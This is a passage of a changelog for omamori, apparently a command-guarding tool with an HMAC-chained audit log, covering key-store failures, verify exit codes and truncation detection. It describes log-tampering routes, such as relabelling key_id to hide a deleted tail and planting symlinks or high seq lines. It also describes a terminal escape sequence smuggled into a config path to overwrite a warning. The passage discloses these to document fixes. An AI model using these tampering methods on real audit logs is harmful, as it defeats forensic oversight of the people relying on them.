  Where the directory *is* listable, the secret's own failure is now reported with the reason `read_secret` produced instead of being flattened into "HMAC secret unavailable" — the same treatment `audit key rotate` has given it since #477.

  `audit verify` exits 2 on every one of these paths, before and after. **What does move is `report --json`:** for an unlistable key directory, `chain_status` changes from `{"status":"unavailable"}` to `{"status":"keyring_unusable","kind":"directory_unreadable"}`, and `omamori doctor` gains a risk-signal line for the same store. No field is added or removed and no exit code changes. This is a store that was previously reported as healthy on both surfaces.

  This does not let `verify` see an interrupted rotation — retired keys with no active key still verify as intact from the verifier's point of view. [#487](https://github.com/yottayoshida/omamori/issues/487) stays open.

- **A rotation that fails after retiring the old key says so, instead of reporting a generic failure.** ([#478](https://github.com/yottayoshida/omamori/issues/478))

  `key rotation failed: {e}` covered five situations. Four of them refuse before the key directory is touched; the fifth — the replacement key could not be created, after the rename — is the one that leaves the store changed, and changed into exactly the interrupted state described above. It now names the file the previous key was moved to and says that this rotation did not create its replacement. It stops there rather than describing the store: the failure can be `AlreadyExists`, which means some other writer has put a file at that path, and predicting what the next command will manage is the shape this release is removing everywhere else.

  This is the one path in the change with no end-to-end test. `rename` and `create_secret` need the same directory permissions, so every state that stops the second stops the first; what remains — a concurrent writer taking the name, `/dev/urandom` failing, `ENOSPC`, `EMFILE` — cannot be scheduled from a test. The wording is pinned by a unit test against the rendering function instead, and the reason is recorded next to it.

- `omamori audit hash-cwd` now reports an unreadable key directory instead of attributing it to a missing secret. The keyring for such a directory is empty rather than partially filled — registering the active key would mean naming it with the epoch the failed scan could not produce — and the anomaly is reported before that emptiness is acted on. Previously the investigator saw only "no audit path or HMAC secret available", which is false when the secret is readable and only the directory is not. ([#477](https://github.com/yottayoshida/omamori/issues/477))

- **The repair suggested for an unreadable key directory no longer names a cause.** Each of the four messages said to fix the *permissions*, which is wrong for the cause this release makes reachable: a listing that stops partway, produced by a detached volume or a failing disk, where a `chmod` fixes nothing. The cause is already in the message and comes from a single constructor, so the repair no longer repeats it. `audit verify` asks for the directory to be listable again; `audit key rotate` asks for listable **and writable**, since it renames and creates — a directory made merely readable still fails there; `doctor` points at `audit verify` instead of repeating the advice, which also brings its risk-signal line back in line with its neighbours. ([#477](https://github.com/yottayoshida/omamori/issues/477))

- The per-entry explanation for an entry written without a key no longer advises fixing the directory. That message is only ever printed once the directory is readable again — verification stops before reading any entry while it is not — so it now says the condition has already cleared, and that this entry stays unverifiable regardless.

- The `audit key rotate` refusal says "No key file was renamed or created" where it previously said "Nothing was changed". `audit-secret.lock` may exist by then; it holds no key material, but the stronger sentence was not true as written. Relatedly, "Old entries will still verify against the retired key file" now prints on success only — it was printed before the attempt, so it also greeted every refusal, where no retired key file exists.

- The warning printed when rotation cannot take the key-store lock now quotes what was observed rather than naming a cause, and names the symptom to expect. Four conditions reach it, and two of them — the lock path being a symlink or not a regular file — are omamori's own file-type guards firing on a planted path. The previous wording described a concurrent reader in all four cases, which filed those two as routine contention and left no way to connect a later tampering verdict back to this warning.

- The warning printed when the writer cannot resolve a key epoch no longer says that fixing the condition restores protection. It protects later entries; the ones written meanwhile carry no HMAC and stay unverifiable, which is what `audit verify` says about them.

- **`omamori audit verify` exit code 2 now also covers "an entry names a key that is not in the keyring".** Exit 2 already meant *cannot verify* (secret unavailable, file missing, I/O error, legacy-only log); a missing key file is the same class. Deliberately not exit 1, which asserts tampering, and not exit 4, whose message instructs the reader to upgrade omamori — useless advice for a key that was renamed or deleted. `omamori report --json` reports `"status": "key_unavailable"` and `omamori doctor` says `chain: cannot verify` rather than `chain: broken`. No existing exit code changes meaning.

  The message this prints is deliberately not an assurance. `key_id` is an ordinary field of `audit.jsonl`, so editing one string is enough to reach this state — no key material, no re-signing — and an unconditional "this is not evidence of tampering" would be an exoneration written by whoever edited the log. omamori now says only what the evidence supports: an id no omamori build emits is reported as altered, an entry omamori itself wrote unprotected is reported as such, and a well-formed epoch id names the file to look for while stating plainly that an edit produces the same state. Exit 2 also now says what happened to the tail-truncation check, matching what exit 4 already said — the shared wording was rewritten by [#470](https://github.com/yottayoshida/omamori/issues/470) in this same release, since the check is no longer suspended by a halt. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **BREAKING**: `audit::report::ChainStatus` gains two variants — `KeyUnavailable { at_seq, key_id }` (an entry names a key the keyring does not hold) and `KeyringUnusable { reason, kind }` (the key directory itself could not be listed, so no entry can be checked against the key it names; `reason` is human-facing and **not** serialized, because it embeds the data directory's absolute path, while `kind` is the path-free classification `--json` consumers should branch on) — and is now marked `#[non_exhaustive]` (zero known reverse dependencies on crates.io — same check and same precedent as `AuditEvent` in #177 B2 and `VerifyResult` in #177 B3). The two are deliberately distinct from each other and from `Unavailable`: `Unavailable` also covers "audit is off" and "there is no log", which `doctor` treats as quiet, and folding an actionable fault into it would remove it from the risk signals. Library-API only; `cargo install`/Homebrew binary users are unaffected. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **BREAKING**: `audit::AuditError` gains a `KeyringUnusable(String)` variant and is now marked `#[non_exhaustive]`. Same rationale and same reverse-dependency check as `ChainStatus` above. Kept apart from `SecretUnavailable` because the active key is often perfectly readable in this state — what failed is listing the directory to learn which epochs exist. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- `audit::VerifyResult` gains `key_unavailable_at: Option<u64>`, `key_unavailable_id: Option<String>`, `key_unavailable_kind: Option<KeyUnavailableKind>` (whether the entry was written unprotected by omamori itself, names an id no writer emits, or names an epoch whose key file is absent — the verifier's remedy text is derived from this rather than assumed), and `keyring_warnings: Vec<String>` (non-fatal keyring problems — a truncated ring, or a file shaped like a retired key that could not be read — which `omamori audit verify` now prints for every verdict). Not breaking: the type is already `#[non_exhaustive]` with `Default`. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- The keyring loads at most 256 **retired** keys (plus the active key and its `"default"` alias), keeping the **highest** indices, and reports the truncation rather than verifying silently against a partial set. Previously the loop had no bound at all. 256 is above any plausible legitimate schedule (weekly rotation for two years is 104) and a measured 200-key ring costs ~26 ms. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **New file in the audit data directory**: `audit-secret.lock`, an empty file used only as an `flock` target. Resolving the active key and rotating it each involve more than one filesystem observation, and a rotation landing between them would pair one epoch's bytes with another epoch's label — the defect this release exists to remove, through a narrower window. The lock serializes the two. It holds no data, is created `0600`, and is never treated as a retired key (the name does not end in `.retired`). Neither creating it nor acquiring it is allowed to be fatal: if either fails the operation proceeds unlocked, because refusing to record an audit event is worse than a rare mislabel. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- `omamori audit hash-cwd` warns when the keyring is truncated or partly unreadable. A shorter candidate list with no indication that the matching key was never tried is a forensic false negative. ([#457](https://github.com/yottayoshida/omamori/issues/457))

### Fixed

- **An unreadable key store no longer switches off the tail-truncation check.** ([#506](https://github.com/yottayoshida/omamori/issues/506))

  `audit verify` compares the chain's end against the high-water-mark to detect a removed tail, and that comparison needs no key. Five states returned before it could run: a symlink planted on the secret path, a key directory that cannot be listed, an epoch record that states no epoch, a rotation that stopped halfway, and an active key missing from a store that already holds entries.

  Measured on `78b27ff`, one store seeded and its tail deleted: exit 3 with the keys intact, exit 2 with the active key renamed, exit 2 with the key directory at mode 0300 — and neither of the last two said one word about the deletion. Making the key material unreadable *was* how a tail got deleted quietly. It is the substitution [#470](https://github.com/yottayoshida/omamori/issues/470) closed for an edited `key_id`, reached through a different door.

  The failure is now recorded on the result and the walk continues. It stays terminal — `halted()` includes it, so every line is tallied rather than trusted and the mark is never written from such a run — and what the walk buys is the checks that never needed a key.

  **Two new false statements had to be avoided on the way, both found by review before any code was written.** Continuing past an unusable key store means every entry reaches the classifier that explains an unresolvable `key_id` — whose two inputs are then spoiled by the same fault, since `highest_known_epoch()` returns 0 on an empty ring. A store nobody had touched would have been told "Either this entry's key_id has been altered, or retired key files were deleted". And a store with an empty log and an unlistable key directory walks zero lines, halts at no entry and breaks nowhere, so `chain_status` would have landed on `Intact` — where `doctor` prints nothing at all, for a store it describes today. Both are pinned by tests that fail without the guard.

  A store-level failure travels **beside** `chain_status` rather than inside it when the two compete. `ChainStatus` holds one value, and exactly one other finding can be true at the same time: a truncated tail. Truncation takes the slot, because it is the finding that was being hidden, and the key failure is reported next to it — on `doctor`, on `report`, and in `audit verify`'s own output.

  One further reassurance was withdrawn rather than left standing: the halted note ended by telling the operator that "the chain does reach the high-water-mark" whenever the sidecar was neither missing nor tampered. That inference held while halting could only happen at an entry. A store whose keys are unusable halts before the first line, so a log with nothing readable in it reached the same note having compared nothing — `hwm_compared` now separates "compared, and it was long enough" from "there was no end to compare".

- **An entry omamori wrote unprotected no longer pins the store at cannot-verify permanently.** ([#483](https://github.com/yottayoshida/omamori/issues/483))

  While the key directory cannot be listed, appends still happen: they carry `key_id: "unresolved"` and no HMAC. That is deliberate — five of the eleven production append sites have no other durable trace, `SECURITY.md`'s forensic semantics state that a missing row implies Allow, and `[audit] strict = true` is what refuses the command rather than dropping the record.

  Verification then *halted* on such an entry, and ADR-0007 forbids rewriting entries. So one line written during a permissions blip held `audit verify` at exit 2 for good — including long after the permissions were fixed. Nothing the operator could do cleared it.

  The entry is now walked past on **two** pieces of evidence that have to agree: the id no keyring can hold, and the no-key sentinel in `entry_hash`. One field alone would not do — `key_id` is an ordinary field of the log, so relabelling an authenticated entry would slide it out of `broken` into a state that no longer halts, which is the exit-2 exploit [#457](https://github.com/yottayoshida/omamori/issues/457) closed, re-entered by a new door. Requiring both means an attacker has to destroy the entry's own hash, and the next line's `prev_hash` then stops matching, so the chain breaks at the line after.

  Everything that needs no key still runs on these entries: `seq` continuity, the `prev_hash` link, and the prune-bind — whose key belongs to the prune point and is in hand. `entry_hash` is not compared, because there is nothing to compare it against. What does **not** advance is `last_verified_seq` and `chain_entries`: the first is what the high-water-mark is written from, and the second is the count this command prints as verified. A prune point is excluded outright — its own key is what the next entry's bind is checked with, and there is none to record.

  Unprotected entries are counted, and the count holds `audit verify` at exit 2. Without it a log made only of them reaches "no entries to verify" and exits **0** — a clean bill of health for a log nothing in it could be checked against, and a hole that exists in neither this change nor [#506](https://github.com/yottayoshida/omamori/issues/506) alone.

  **The final line of a log is not covered and this is accepted.** Nothing follows it to hold a `prev_hash`, so forging both fields there is undetectable. Holding the command at exit 2 whenever any unprotected entry is present is what bounds the consequence.

  **Three things review caught that the first version got wrong, all of them measured before being fixed.**

  The append path advances the high-water-mark for *every* entry it writes, unprotected ones included. The verifier deliberately does not advance `last_verified_seq` past an unprotected entry — that value is what a later run's mark gets written from — and then compared the mark against it. A store whose last entry was written while the keys were unreadable reported `exit 3, audit log tail may have been truncated` on a log nothing had been removed from, printing "chain intact" one line above it. That trades a permanent exit 2 for a permanent false accusation, which is the worse of the two. The comparison end and the write end are now separate values: the comparison uses the last seq walked, the write still uses the last seq authenticated, and a run that walked past an unprotected entry writes no mark at all.

  `report --json` called such a store `intact`. The chain's links genuinely are intact, which was the argument — but a consumer branching on that value concludes every entry was checked, while `audit verify` exits 2 on the same store, and before this change those entries reached the JSON as `key_unavailable`. `ChainStatus` gains `Unprotected { entries }` rather than leaving a false green on the machine-readable surface.

  The head of the log skipped every check. Its genesis anchor cannot be *computed* without the key, but what omamori writes there is a constant — `seq: 0` and the no-key sentinel in `prev_hash` — and both are comparable without one. Without that, replacing a whole log with unprotected lines carrying any position and any anchor landed on the coverage complaint instead of on a broken chain.

  Two operator-facing sentences were rewritten to match what can actually be observed. `audit verify`'s never-protected explanation used to state that omamori wrote the entry itself and that the condition had cleared — an acquittal derived from two fields an attacker can write. It now says the fields disagree and to treat it as possible tampering, which is the only state that still reaches it. And `doctor`'s "restore the retired key file" advice, right for one of the three conditions behind that status and wrong for the other two, now names the cause and delegates the repair to `audit verify`, like every sibling line in that list.

- **`break-glass` no longer promises audit logging before it has checked whether auditing runs.** ([#492](https://github.com/yottayoshida/omamori/issues/492))

  The confirmation prompt printed "All bypassed executions will be logged to the audit chain." fifteen lines before the first `load_config`, and so before anything had looked. With `[audit] enabled = false` nothing was logged and the sentence that obtained consent was simply untrue. The same held for an audit path that does not resolve, which `AuditLogger::from_config` refuses identically — a predicate reading only `enabled` would have kept printing the reassuring sentence there.

  The prompt now says one of six things, because "recorded", "verifiable afterwards" and "allowed to run at all" are three separate promises and the operator is consenting to all of them. Auditing off, or a path that will not resolve: nothing is recorded, and the path error is named so it can be acted on. A resolved path whose log cannot be read: the append is attempted and fails. A healthy store: the original sentence, unchanged, byte for byte. A degraded key store: entries are written but carry no signature, and restoring the key later does not repair them (ADR-0007 forbids rewriting an entry). A config that could not be read at all: this command cannot tell, said plainly rather than borrowing either verdict.

  **Under `[audit] strict = true` the third of those is a refusal, not an omission.** A failed append returns exit 2 from the hook layer, so the bypass the operator is authorising does not run. Reporting it as "will still run, unrecorded" would have been a second false promise of exactly the kind this issue is about — and the state is reachable: a symlink planted on `audit.jsonl` produces it, which is one of the cases [#471](https://github.com/yottayoshida/omamori/issues/471) was about.

  Telling those last two apart needs more than the flags already on `AuditSummary`. `enabled` does not answer it — `AuditLogger::from_config` also refuses when the audit path does not resolve, and `enabled` is `true` there. Neither does `path_error`, which is `Some` in **both** of those unrelated states. `AuditSummary` gains `logger_available`, mirroring `from_config`'s own predicate, so "nothing will be written" and "the write will fail" stop sharing a sentence.

  The missing-active-key case is held apart from the other degraded ones, because it is the only state whose outcome is genuinely uncertain — the next append tries to mint a key and often succeeds, protecting the very entry being asked about. `UnprotectedReason::summary`'s own doc records that measurement; a single "cannot be verified later" sentence would have stated the opposite of what usually happens there. The unreachable `None` arm is attached to the cautious sentence rather than that one, so a state added later to this `#[non_exhaustive]` type inherits caution instead of reassurance.

  The question is asked through `audit_summary`, not `AuditLogger::from_config`. The latter runs `load_signing_key`, which **creates a key file** when none is there: a write, performed while asking a question, before the operator has agreed to anything. `audit_summary` has always been the read-only form and says so in its doc, but nothing measured it — a test now pins that the store's directory listing is still empty afterwards, with the writer's path on the identical directory as the control.

  One clause that is true only at the moment it is printed: `load_config` runs once before the prompt and again after the answer, so a config edited during the operator's keystrokes is described by the earlier read. That is inherent to checking before asking, and strictly better than the unconditional sentence it replaces.

  **Residual — the check asks whether the log can be read, not written.** A log that opens for reading and refuses writing (mode `0400`, a read-only mount, an `audit.path` pointed at a file this user cannot write) leaves `path_error` empty, so the reassuring sentence is still printed while every append fails. This is narrower than what it replaces — the old sentence was unconditional in every state — but it is the same class as the defect being closed, and it is reachable under this change's own threat model. Tracked separately rather than widened into this change: a writability probe is not a read, and deciding what it may create is its own question.

- **The two key-store warnings #457 added now pass through the throttle and the AI-disclosure gate they were bypassing.** ([#473](https://github.com/yottayoshida/omamori/issues/473))

  Scoped deliberately: `load_signing_key_locked` reaches four other unconditional printers — the occupied-secret-path message and the epoch-advance failure — and review measured that both also repeat per command in states nothing on disk resolves. They are the same class and are tracked separately rather than swept in here, so the headline says which warnings this covers.

  `load_signing_key` runs from `AuditLogger::from_config`, which the PATH shim builds on every guarded command. The two warnings [#457](https://github.com/yottayoshida/omamori/issues/457) added printed from there unconditionally, so a key directory that stayed unreadable produced them once per command — and this repository already had both mechanisms for exactly that: the 300-second stderr sentinel from [#359](https://github.com/yottayoshida/omamori/issues/359), and SEC-R5's rule against printing literal repair commands into a session an AI is reading.

  The throttle moves to `warn_throttle`, shared rather than private to `shim`, and takes a **sentinel per warning kind, per store**. Sharing one would have let the first warning silence a different condition for five minutes — an unlistable key directory and an interrupted rotation need different actions — and would have let `--config` pointed at one store silence another, which also makes in-process tests suppress each other. The sentinel still lives under `~/.omamori` and never in the audit data directory, because every warning it gates fires when something about that directory is unreadable.

  **Throttling applies to the shim's constructor only.** `AuditLogger::from_config` is unchanged and stays loud; `from_config_throttled` is what four of the shim's five logger constructions use; the fifth, the strict-mode gate, stays on the loud `from_config` deliberately. A separate constructor rather than a parameter, so a call site added later inherits "say it" and has to opt into silence — the direction [#510](https://github.com/yottayoshida/omamori/issues/510) established for the audit status catch-all. Throttling at the print site instead would have let a background shim invocation silence the answer to a question a person had just typed, and `audit key rotate`'s failure message points at "the condition reported above", which is this warning.

  **The disclosure gate withholds the repair and nothing else**, and only one of the four reasons has one to withhold. The condition is stated in every case — suppressing the observation would hide a degraded key store from its reader, which inverts what SEC-R5 is for.

  The interrupted-rotation warning is throttled but **not** gated, and the issue's own description is why that had to be checked rather than assumed: it called that warning "a recovery procedure", and reading the whole of what its three shapes produce, there is no procedure in it. The parts are an observation, a consequence for entries already written, and one prohibition — do not copy a `.retired` file over `audit-secret`. Withholding a prohibition from the reader most likely to perform the action it forbids would remove the sentence from the audience it was written for, and that action destroys the key its own newer entries were signed with.

- **SECURITY.md now states the two rules governing operator warnings, and the four residual risks in them.** ([#518](https://github.com/yottayoshida/omamori/issues/518), [#519](https://github.com/yottayoshida/omamori/issues/519), [#520](https://github.com/yottayoshida/omamori/issues/520), [#521](https://github.com/yottayoshida/omamori/issues/521))

  Neither rule was written down. Throttling appeared only as one clause inside the forward-unknown-`chain_version` section, describing a Layer 1 / Layer 2 asymmetry for one warning; SEC-R5 — withhold literal repair commands from an AI session — appeared **nowhere**, existing only in code and tests. Recording the four residuals `#473`'s review found meant first saying what they are residuals of.

  The rules as written also state the two boundaries that are easy to lose: the sentinel must stay out of the audit data directory, because every warning it gates fires when that directory is unreadable; and a prohibition is never withheld, because "do not copy a `.retired` file over `audit-secret`" has to reach the reader most likely to do it.

- **SECURITY.md records the two residual risks the break-glass prompt ships with.** ([#514](https://github.com/yottayoshida/omamori/issues/514), [#515](https://github.com/yottayoshida/omamori/issues/515))

  Both were found by review while closing #492 and neither is fixed. The prompt's check asks whether the audit log can be *read*, so a log that opens for reading and refuses writing still gets the reassuring sentence — and under `[audit] strict = true` the bypass is then refused rather than run unrecorded, the opposite of what was said. And the path shown on that prompt is sanitized against control characters but not bidirectional overrides, so it can render in an order other than its bytes. Written beside the strict-mode paragraph they belong to rather than in a section of their own, since that paragraph already describes the enforcement the first one contradicts.

- **Control characters in an absolute `audit.path` no longer reach the terminal.** ([#492](https://github.com/yottayoshida/omamori/issues/492))

  `AuditConfig::validate` strips them only on the relative-path branch — where it discards the override anyway — so an absolute path went through verbatim into `AuditSummary::path_error`, which `status` prints and which `break-glass` now prints two lines above its consent prompt. `ESC[2A` plus `ESC[K` is cursor-up-two and erase-line: enough to overwrite the warning the operator is answering. Sanitized in `audit_summary` where the string is built, so both display sites are covered, using the same substitution `provenance::sanitize` applies to `parent_process`. `config.toml` is attacker-controlled by that function's own comment, so this is the same threat model, not a new one.

- **`doctor` and `report` no longer call a broken audit store healthy.** ([#471](https://github.com/yottayoshida/omamori/issues/471) items 2 and 3, [#487](https://github.com/yottayoshida/omamori/issues/487))

  `aggregate_report` mapped every `verify_chain` failure it did not name to `ChainStatus::Unavailable`, and `needs_attention()` treats `Unavailable` as quiet — correctly, because it also means "auditing is off" and "there is no log yet". Everything else that shared the bucket inherited that silence: a symlink planted on the audit log, a symlink on the key, a key rotation that stopped between filing the old key and creating its replacement, an unreadable key, an unresolvable `HOME`. `verify` reported each of them; `doctor` said `Last 30 days: quiet` and `report` said `Audit log: unavailable`.

  Rather than lifting the faults out one at a time, **the default is inverted**. Every error `verify_chain` can return was enumerated and given a destination; the two that genuinely mean "there is nothing to check yet" are named and stay quiet, and everything else — including any failure added later — is loud. For a tool whose product is trustworthy reporting, that is the direction the default belongs in.

  The classification happens where the information is: an `io::Error` alone cannot say whether it came from the log or the key, so `verify_chain` labels it at the call site that still knows. `kind` is path-free and stable for `--json` consumers; `reason` carries the directory and stays out of the serialized form, as `KeyringUnusable` already did. Exit codes do not move — `verify` said cannot-verify for all of these already, and still does.

  `keyring_warnings` also reaches `doctor` now. `verify_chain` had built them since [#457](https://github.com/yottayoshida/omamori/issues/457) and nothing read them, so a store with one damaged retired key printed a warning from `verify` while `doctor` said quiet and `report` said intact — and the chain genuinely *is* intact there, which is why this travels beside `chain_status` rather than moving it, the way `hwm_tampered` already does. `KeyringAnomaly::Unreadable` now names the full path rather than the bare file name, matching its `DirectoryUnreadable` sibling.

  **Two states nearly stayed in the quiet bucket by name alone.** The two quiet errors were called "there is no log yet" and "the first key has not been minted", and neither checked. Review measured both: deleting `audit.jsonl` outright left `doctor` saying `quiet`, and so did deleting the active key of a store that already held entries — the second while `status` was warning about the same store. Quiet now requires evidence that nothing was ever written, which is on disk and costs two stats: `audit.jsonl.hwm` is created by the first append and is not removed with the log, so a sidecar beside an absent log says the log existed. The second case matters beyond silence — the next append mints a *different* secret under the same id, after which the existing entries read as tampered permanently.

  The fixture that was supposed to cover the second one was named `fresh-store-no-key` and appended before removing the key, so it pinned the hole as correct. Renaming it to what it actually built is what made the question visible.

  Worth recording how the inversion nearly shipped unmeasured: a falsification probe that reverted the catch-all to `Unavailable` took **no test down**. Every loud state reachable through `verify_chain` needs a store broken a particular way, so each fixture lands on a named arm and the default itself is only reachable by a variant `verify_chain` no longer produces. The mapping is now a function that can be handed an error directly, and the probe fails against it.

- **`omamori status` no longer reports the audit layer healthy while entries are being written without HMAC protection.** ([#471](https://github.com/yottayoshida/omamori/issues/471), the `status` half)

  `status` judged health with `read_secret(…).is_ok()`, which opens the key by name and therefore needs only *search* permission on the directory holding it. The writer goes through `scan_key_dir`, which needs to *list* it. At mode `0300` the first succeeds and the second does not, so the writer fell back to recording entries with no HMAC and no key epoch — while `status` printed `[ok] Layer 3 (audit)`. The two agreed before [#457](https://github.com/yottayoshida/omamori/issues/457), when both went through `read_secret`.

  Both surfaces now ask the same question, through one shared predicate rather than two copies of a condition — the move `classify_secret_failure` already makes between rotation and verification, for the reason recorded there: two commands disagreeing about one store is the defect being closed, and a duplicated condition is one edit away from disagreeing again.

  The predicate stops where a reader must: it decides from the directory listing, and `status` adds one further observation of its own — the same `read_secret` call the writer makes. Neither can see a key mint that is attempted and fails, because reaching that would mean creating a key file as a side effect of asking for status. **No key-store lock is taken**, deliberately: `status` reports an observation, not an atomic one, and a concurrent rotation can make it stale. What is restored is *which question is asked*, not that the answer is simultaneous with the writer's.

  The warning also names its cause. `HMAC secret missing` was the only wording available, and at `0300` it is false in both halves — nothing is missing, and the cause is the directory. `status` now prints the reason the writer would give: an unlistable key directory, an epoch record that states no epoch, or an unusable active key.

  The guarantee is one-directional and stays that way: `[ok]` implies the entry is protected, not the reverse. A store with no active key warns and then mints one on the next append, and a test pins that asymmetry so it reads as a decision rather than a defect. That case is also why the reason for a missing active key states only what was observed: an earlier draft shared one "entries are recorded without HMAC protection" clause across every reason, which review caught and a release build confirmed — with the key moved aside, the next append minted a replacement and the entry it wrote *did* carry an HMAC, so the line would have stated the opposite of what the very next command did.

- **A verification halt no longer hides a deleted tail.** ([#470](https://github.com/yottayoshida/omamori/issues/470), the high-water-mark half)

  `omamori audit verify` stops authenticating at an entry it cannot check — one declaring an unrecognized `chain_version`, or naming a `key_id` the keyring does not hold. It also used to stop comparing the chain's end against the high-water-mark, which needs no key and says nothing about authentication. That made a two-step attack free: rewrite one entry's `key_id` to an epoch this store has no file for — an ordinary text field, no key material, every hash on the line untouched — then delete as much of the tail as you like.

  Measured on v0.16.0 before the fix: exit 2, "cannot verify from entry #1", and not one word about the removal. Deleting the same lines *without* the relabel reported exit 3 and named the truncation. Editing one string was enough to swap the verdict, and [#457](https://github.com/yottayoshida/omamori/issues/457) had recently made that string a far cheaper trigger than forging a `chain_version`, which was the only route the original analysis considered.

  The comparison and the write are now gated separately, by what each can honestly use. The **comparison** runs whatever halted, against the last `seq` *stated* by a line at or after the halting line — that line included, and unverified by definition. Only a stated value counts, and it is the last one rather than the largest: a line that omits `seq` is reported at the position it should have occupied, which is one past the last verified entry and would compare the mark against the halt point instead of the file; and a maximum would let one line planted anywhere in the remainder answer for the end. Both were caught in review, and both are the same failure the halt gate originally existed to prevent, arriving by a different door. The **write** still comes from the last authenticated `seq` and still only from a run that halted nowhere; that half of the original judgement is load-bearing, since the mark is what every later run compares against. A halted run therefore reports a missing or unreadable mark without repairing either, and the messages say so rather than claiming a reset that did not happen.

  When truncation is found it outranks the halt on **all three surfaces that render a verdict**: `audit verify` exits 3 rather than 2 or 4, `report --json` reports `truncated`, and `doctor` prints the truncated line. Swapping one verdict for another was the point of provoking the halt, so a fix that reached only the exit code would have left the swap working for every `--json` consumer. Exit 3 is a new value for a byte-identical file, so it is recorded in CONTRACT.md's revision log.

  Two claims that stopped being true were corrected rather than left standing: SECURITY.md's Defense Boundary Matrix said truncation detection was "also suspended" during a halt, and both halted CLI messages ended on "Tail-truncation detection is suspended while this entry is present." — a sentence that told an attacker exactly what one edited field bought.

  **Residual risk, stated rather than closed**: the compared end is not authenticated, so an attacker who deletes the tail *and* renumbers the line the file then ends on hides the removal again. That is strictly narrower than changing a single character, and it is not equivalent to authentication. **[#470](https://github.com/yottayoshida/omamori/issues/470) stayed open** for the rest of what it proposes — `seq` continuity and `prev_hash` linkage across the halted region — which this release deliberately did not do: in a region the binary cannot authenticate, an attacker writes those fields too, so passing the check would assert nothing, and a future `chain_version` that redefines them would make it fail on genuine logs. (Superseded: see the entry at the top of this file. The first reason turned out to apply equally to the high-water-mark comparison this release *did* keep running, and the second only to a halt at an unrecognized `chain_version`, which is where the scan still does not go.)

- **The post-prune high-water-mark no longer follows a `seq` nobody signed.** ([#461](https://github.com/yottayoshida/omamori/issues/461), the high-water-mark half)

  After a prune rewrites the log, the mark has to be recomputed from what remains. It took the largest `seq` among the retained lines, read straight out of the JSON, with nothing checking whether that line came from omamori — so a planted line with a high `seq` put the mark wherever its author chose. No key was needed to write it: this recomputation was the only thing that read the field back.

  What that buys is a false accusation rather than concealment. `omamori audit verify` reports a truncated tail when the mark sits *above* the chain, so a raised mark makes it say the log was cut when nothing was removed — and keeps saying it, since prune is the only thing that recomputes the mark and it runs once per 1000 appends. Lowering the mark, which is what would hide a removal, is not reachable this way because the mark is a maximum. The defect is that tamper-evidence about the log was being taken from the log.

  The mark now comes from an entry that authenticates against the key its own `key_id` names, resolved through the same keyring `verify` uses — so an entry signed with a **retired** key still counts, which an active-key-only check would have missed. Entries are tried in descending `seq` order and the first one that authenticates wins, so the usual case costs one HMAC rather than one per retained entry.

  Review caught a second, narrower case in the same function: prune points were being excluded by `command` name alone, carried over from the code this replaced. `_prune` is a name a user can run, and such an entry is signed with a real `seq` — dropping it put the mark one below the chain whenever it was the highest retained, which cannot detect that entry's removal. The exclusion now checks all three fields that identify a prune point, which keeps the real one out and lets the ordinary entry in.

  Two states leave the mark alone rather than guessing. When nothing retained authenticates — including a keyring that holds nothing usable, which arrives the same way because every lookup misses — the previous mark stays and the warning says which of the two it was, since one is a key-store fault an operator can fix. And with no secret at all **the prune does not run**: `hmac_bytes(None, …)` returns the fixed string `NO_HMAC_SECRET`, so the prune point replacing the removed entries would carry a `target_hash` and an `entry_hash` any reader can reproduce. Keeping the entries is the lesser loss, and the log now says why it is growing.

  Worth recording how thin the previous coverage was: **every prune test passed `audit_path: None`, which skips the recomputation entirely**, so no test had ever entered that block. An implementation that simply never wrote the mark would have been green. The four new tests are the first to reach it, and each was checked against a mutation that isolates it — reverting to the unauthenticated maximum moves the mark to the planted `9999999` instead of `1199`, and authenticating against the active key alone leaves it at `0` on a store whose retained entries predate a rotation.

  **The other half of [#461](https://github.com/yottayoshida/omamori/issues/461) is not closed**: a prune that removes a range containing unverifiable entries still leaves no record of it, so a `verify` reporting exit 4 before the prune reports exit 0 after. That needs a field `AuditEvent` does not have, which makes it a `chain_version` question rather than a change to this recomputation. The issue stays open.

- **A `protected_paths` entry of two or more components no longer stops applying when the working directory cannot be resolved.** ([#460](https://github.com/yottayoshida/omamori/issues/460))

  Relative targets are resolved against the process's working directory before `protected_paths` is matched, and matching walks a contiguous window of path components. A single-component entry — every entry in the default config — completes that window out of the target's own components, so the synthetic `/` root that stood in for an unresolvable directory gave the same verdict as the real one. Two or more components can need the leading part of the window to come from the base: with the real directory the pattern matches, against `/` it silently does not, and escalation to Block was skipped. #175 documented that limit in a doc comment and left the behaviour.

  Escalation now happens where the information is missing, rather than a decision being made without it — and only there. The config has to carry an entry whose window is wider than one component, and the target has to be relative. **Absolute patterns are not exempt**: a first draft excluded them on the grounds that an absolute *target* never consults a base, which is true and beside the point — review caught that the dependency runs through the target's resolution. `protected_paths = ["/tmp/proj/secret"]` with a real directory of `/tmp/proj` and a relative target `secret` matches; against the synthetic root the target resolves to `/secret`, which cannot contain that window. Excluding absolute patterns re-opened, inside the exclusion, the hole this change closes. `.` and `..` do contribute nothing — normalisation drops the first and pops the second, so neither can appear in a resolved path — which keeps `protected_paths = ["."]` at one component, the config [#458](https://github.com/yottayoshida/omamori/issues/458) pinned as writable-but-never-matching.

  Measured against a `2ceade2` build with an unlinked working directory: a two-component config left the rule's own action in place where this build blocks and names the reason; a single-component config produced byte-identical output on both.

  `process_base_or_root` is gone. It applied the fallback unconditionally, which is only sound for patterns that need no base, so the choice moved next to the check that decides whether it is sound for the config in hand — callers now pass `process_base()`'s `Option` straight through. `evaluate_context` takes `Option<&Path>` accordingly (a signature change to a public function; crates.io reverse dependencies were checked and are zero). `explain` reports an unresolved base as such instead of printing `/`, and its `--json` field is `null` rather than `"/"`, so a consumer can tell "resolved to the root" from "there was no base".

- **`omamori test`'s Context section can now fail, and a failure reaches the exit code.** ([#458](https://github.com/yottayoshida/omamori/issues/458))

  Both arms of the section's match printed the same status word, so the rows reported success whatever the evaluation returned. Nothing consumed the result either — the exit code was computed from the Detection section alone — so even a real verdict would have been display-only. The section is the one CONTRACT.md names for verifying G-1, and it had no test at all, which is the direct explanation for how a check that cannot fail survived there.

